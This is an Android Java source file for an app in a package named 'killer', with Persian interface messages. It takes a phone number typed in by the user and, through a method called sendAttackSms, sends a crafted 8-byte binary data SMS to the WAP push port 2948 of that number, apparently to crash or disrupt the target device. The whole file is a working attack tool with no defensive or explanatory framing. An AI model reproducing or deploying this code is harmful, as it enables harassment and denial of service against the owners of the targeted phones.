
package com.example.killer;

import android.Manifest;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final int SMS_PERMISSION_CODE = 100;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        EditText phoneInput = findViewById(R.id.phoneInput);
        Button startButton = findViewById(R.id.startButton);

        startButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                String number = phoneInput.getText().toString().trim();
                if (number.isEmpty()) {
                    Toast.makeText(MainActivity.this, "لطفاً شماره را وارد کنید", Toast.LENGTH_SHORT).show();
                    return;
                }

                if (ContextCompat.checkSelfPermission(MainActivity.this, Manifest.permission.SEND_SMS)
                        != PackageManager.PERMISSION_GRANTED) {
                    ActivityCompat.requestPermissions(MainActivity.this,
                            new String[]{Manifest.permission.SEND_SMS}, SMS_PERMISSION_CODE);
                } else {
                    sendAttackSms(number);
                }
            }
        });
    }

    private void sendAttackSms(String targetNumber) {
        try {
            byte[] payload = new byte[]{
                    0x01, 0x06, (byte) 0x88, (byte) 0x80,
                    (byte) 0x80, (byte) 0x80, 0x00, (byte) 0xBE
            };

            SmsManager smsManager;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                smsManager = getSystemService(SmsManager.class);
            } else {
                smsManager = SmsManager.getDefault();
            }

            smsManager.sendDataMessage(
                    targetNumber,
                    null,
                    (short) 2948,
                    payload,
                    null,
                    null
            );

            Toast.makeText(this, "پیام ارسال شد", Toast.LENGTH_SHORT).show();
        } catch (Exception e) {
            Toast.makeText(this, "خطا: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == SMS_PERMISSION_CODE && grantResults.length > 0
                && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            Toast.makeText(this, "مجوز داده شد، دوباره دکمه را بزنید", Toast.LENGTH_SHORT).show();
        }
    }
}
